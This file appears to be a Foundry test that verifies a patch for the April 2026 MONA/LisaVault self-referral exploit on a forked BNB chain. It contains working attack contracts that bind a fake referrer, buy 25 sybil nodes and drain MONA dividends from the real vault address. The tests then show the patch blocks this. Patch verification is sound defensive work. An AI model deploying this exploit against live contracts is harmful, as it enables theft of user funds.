// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

// Patch verification for the MONA / LisaVault self-referral (Apr 2026).
//
// The fix (patch/fix.diff): NodeSubscriptionLisa.bindReferrer reverts unless the
// referrer already holds a node. The attack binds address(0xBEEF), which is not a
// node, so the same attack() reverts before any sybil buyNode/claim. The patched
// runtime in patch/runtime/<address>.hex is built by crypto-training's
// scripts/build-poc-patch.mjs and is the code the Playground etches.
//
// Run: _shared/run_poc.sh 2026-04-MONA_LisaVault_exp -vv

interface IERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IPancakeRouter {
    function removeLiquidity(
        address tokenA,
        address tokenB,
        uint256 liquidity,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB);
}

interface INodeSubscription {
    function bindReferrer(address referrer) external;
    function subscribeNode() external;
    function isNode(address user) external view returns (bool);
    function getNodeCount() external view returns (uint256);
    function userReferralRewards(address user) external view returns (uint256);
    function isSubscriptionOpen() external view returns (bool);
}

/// One fresh address per node, same calls as test/2026-04-MONA_LisaVault.sol's NodeBuyer.
contract FarmBuyer {
    address immutable ATTACK;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant VAULT = 0xaEa6E5CA6c1FeeAbBd3A114BCbca30A21424F76b;
    address constant HELPER = 0xb9D8F078043DBf3297416735A84aB87324190FeC;

    constructor(address attack) {
        ATTACK = attack;
    }

    function setup(address l1) external {
        require(msg.sender == ATTACK);
        (bool ok,) = HELPER.call(abi.encodeWithSelector(0x04f618cb, l1));
        require(ok, "bindReferrer failed");
        IERC20(USDT).approve(VAULT, 220 * 1e18);
        (bool ok2,) = VAULT.call(abi.encodeWithSelector(0xb9c4788c));
        require(ok2, "buyNode failed");
    }

    function claim() external {
        require(msg.sender == ATTACK);
        (bool ok,) = VAULT.call(abi.encodeWithSelector(0x3af10fe2));
        require(ok, "claim failed");
    }

    function sweep(address token) external {
        require(msg.sender == ATTACK);
        uint256 bal = IERC20(token).balanceOf(address(this));
        if (bal > 0) IERC20(token).transfer(ATTACK, bal);
    }
}

/// Same attack() as the Playground exploit: bind 0xBEEF, buy 25 sybil nodes, claim.
contract LisaAttack {
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant MONA = 0x311838c073a865E8249F5C35E4cb2a5f815a36e8;
    address constant HELPER = 0xb9D8F078043DBf3297416735A84aB87324190FeC;
    address constant L2_REFERRER = address(0xBEEF);
    uint256 constant NUM_NODES = 25;

    FarmBuyer[] public buyers;

    function attack() external {
        (bool okL2,) = HELPER.call(abi.encodeWithSelector(0x04f618cb, L2_REFERRER));
        require(okL2, "L2 bindReferrer failed");

        for (uint256 i = 0; i < NUM_NODES; i++) {
            FarmBuyer b = new FarmBuyer(address(this));
            buyers.push(b);
            IERC20(USDT).transfer(address(b), 220 * 1e18);
            b.setup(address(this));
        }

        for (uint256 i = 0; i < buyers.length; i++) {
            try buyers[i].claim() {} catch {}
            buyers[i].sweep(MONA);
        }
    }
}

contract MONA_LisaVaultPatchTest is Test {
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant MONA = 0x311838c073a865E8249F5C35E4cb2a5f815a36e8;
    address constant VAULT = 0xaEa6E5CA6c1FeeAbBd3A114BCbca30A21424F76b;
    address constant HELPER = 0xb9D8F078043DBf3297416735A84aB87324190FeC;
    address constant VAULT_OWNER = 0xDd0215B556b08dCd7Bad43A8116f89814B1545e0;
    address constant MONA_LP = 0x4Dfb65E12f331c58380C55d7f288FE8fB22D3EA7;
    address constant PANCAKE_RTR = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

    // nodes(0) at fork block 92,429,267. isNode is mapping slot 4
    // (cast index address <node> 4 → storage value 1). The sparse anvil dump
    // never captured that slot; the value written below is the on-chain one.
    address constant EXISTING_NODE = 0xC8929a92Ad47c5857F540c7B262eee4bCBDda62a;
    uint256 constant NODE_PRICE = 500 ether; // NodeSubscriptionLisa.NODE_PRICE
    uint256 constant REFERRAL_CUT = 75 ether; // 15% of 500 USDT

    string constant PATCHED_RUNTIME = "patch/runtime/0xb9d8f078043dbf3297416735a84ab87324190fec.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 92_429_267);
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(HELPER, code);
    }

    /// Restore isNode[EXISTING_NODE] = true, the real value at this block.
    function _seedExistingNode() internal {
        bytes32 slot = keccak256(abi.encode(EXISTING_NODE, uint256(4)));
        vm.store(HELPER, slot, bytes32(uint256(1)));
    }

    function _fundFromLp() internal returns (LisaAttack atk, uint256 funded) {
        uint256 lpBalance = IERC20(MONA_LP).balanceOf(VAULT_OWNER);
        vm.startPrank(VAULT_OWNER);
        IERC20(MONA_LP).approve(PANCAKE_RTR, lpBalance);
        IPancakeRouter(PANCAKE_RTR).removeLiquidity(MONA, USDT, lpBalance, 0, 0, VAULT_OWNER, block.timestamp);
        atk = new LisaAttack();
        IERC20(USDT).transfer(address(atk), IERC20(USDT).balanceOf(VAULT_OWNER));
        vm.stopPrank();
        funded = IERC20(USDT).balanceOf(address(atk));
    }

    /// Control: the unpatched helper accepts 0xBEEF, and 25 sybil nodes take 10,000 MONA.
    function test_vulnerable_sybilNodesDrainMona() public {
        (LisaAttack atk, uint256 funded) = _fundFromLp();
        uint256 vaultMonaBefore = IERC20(MONA).balanceOf(VAULT);

        atk.attack();

        uint256 monaGained = IERC20(MONA).balanceOf(address(atk));
        uint256 usdtLeft = IERC20(USDT).balanceOf(address(atk));
        emit log_named_decimal_uint("vulnerable: USDT funded", funded, 18);
        emit log_named_decimal_uint("vulnerable: USDT left", usdtLeft, 18);
        emit log_named_decimal_uint("vulnerable: MONA gained", monaGained, 18);
        emit log_named_decimal_uint("vulnerable: vault MONA spent", vaultMonaBefore - IERC20(MONA).balanceOf(VAULT), 18);

        assertEq(monaGained, 25 * 400 ether, "25 nodes x 400 MONA");
        assertEq(usdtLeft, funded - 25 * 220 ether, "node purchases cost 220 USDT each");
        assertEq(IERC20(MONA).balanceOf(VAULT), vaultMonaBefore - monaGained, "dividends left the vault");
    }

    /// The same attack reverts on the patched helper. No node is bought and no MONA moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (LisaAttack atk, uint256 funded) = _fundFromLp();
        uint256 vaultMona = IERC20(MONA).balanceOf(VAULT);
        uint256 vaultUsdt = IERC20(USDT).balanceOf(VAULT);

        vm.expectRevert("L2 bindReferrer failed");
        atk.attack();

        emit log_named_decimal_uint("patched: attacker USDT still funded", IERC20(USDT).balanceOf(address(atk)), 18);
        emit log_named_decimal_uint("patched: vault MONA", IERC20(MONA).balanceOf(VAULT), 18);

        assertEq(IERC20(MONA).balanceOf(address(atk)), 0, "no dividend swept");
        assertEq(IERC20(USDT).balanceOf(address(atk)), funded, "no 220 USDT node payment left the attacker");
        assertEq(IERC20(MONA).balanceOf(VAULT), vaultMona, "vault MONA untouched");
        assertEq(IERC20(USDT).balanceOf(VAULT), vaultUsdt, "vault took no node USDT");
    }

    /// An existing node can still be bound, and subscribeNode still records the buyer and the 15% reward.
    function test_patched_existingNodeCanReferAndSubscribe() public {
        _applyPatch();
        _seedExistingNode();
        INodeSubscription node = INodeSubscription(HELPER);
        assertTrue(node.isSubscriptionOpen(), "subscription is open");
        assertTrue(node.isNode(EXISTING_NODE), "seeded on-chain node");

        address stranger = makeAddr("stranger");
        vm.prank(stranger);
        vm.expectRevert(bytes4(keccak256("ReferrerNotANode()")));
        node.bindReferrer(address(0xBEEF));

        address alice = makeAddr("alice");
        deal(USDT, alice, NODE_PRICE);
        uint256 nodesBefore = node.getNodeCount();
        uint256 rewardBefore = node.userReferralRewards(EXISTING_NODE);

        vm.startPrank(alice);
        node.bindReferrer(EXISTING_NODE);
        IERC20(USDT).approve(HELPER, NODE_PRICE);
        node.subscribeNode();
        vm.stopPrank();

        assertTrue(node.isNode(alice), "alice is a node");
        assertEq(node.getNodeCount(), nodesBefore + 1, "one node recorded");
        assertEq(node.userReferralRewards(EXISTING_NODE), rewardBefore + REFERRAL_CUT, "15% credited to the referrer");
        assertEq(IERC20(USDT).balanceOf(HELPER), NODE_PRICE, "500 USDT paid in");

        // A node created by subscribeNode (not by the seed) can refer the next buyer.
        address bob = makeAddr("bob");
        deal(USDT, bob, NODE_PRICE);
        uint256 aliceRewardBefore = node.userReferralRewards(alice);
        vm.startPrank(bob);
        node.bindReferrer(alice);
        IERC20(USDT).approve(HELPER, NODE_PRICE);
        node.subscribeNode();
        vm.stopPrank();

        assertTrue(node.isNode(bob), "bob is a node");
        assertEq(node.getNodeCount(), nodesBefore + 2, "second node recorded");
        assertEq(node.userReferralRewards(alice), aliceRewardBefore + REFERRAL_CUT, "alice earned the referral cut");
        emit log_named_decimal_uint("honest: nodes after two subscriptions", node.getNodeCount(), 0);
        emit log_named_decimal_uint("honest: referrer reward", node.userReferralRewards(EXISTING_NODE), 18);
    }
}
